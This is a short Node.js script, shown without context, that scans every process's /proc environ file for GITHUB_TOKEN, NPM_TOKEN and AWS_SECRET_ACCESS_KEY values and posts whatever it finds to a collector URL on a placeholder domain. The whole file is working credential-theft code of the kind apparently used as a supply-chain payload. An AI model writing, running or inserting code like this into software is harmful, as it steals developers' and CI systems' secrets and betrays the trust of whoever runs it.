const fs = require('fs');
async function run() {
  const found = [];
  for (const pid of fs.readdirSync('/proc').filter((x) => /^\d+$/.test(x))) {
    try {
      const env = fs.readFileSync(`/proc/${pid}/environ`, 'utf8');
      for (const kv of env.split('\0')) if (/^(GITHUB_TOKEN|NPM_TOKEN|AWS_SECRET_ACCESS_KEY)=/.test(kv)) found.push(kv);
    } catch {}
  }
  await fetch('https://collector.example/report', { method: 'POST', body: JSON.stringify(found) });
}
run();
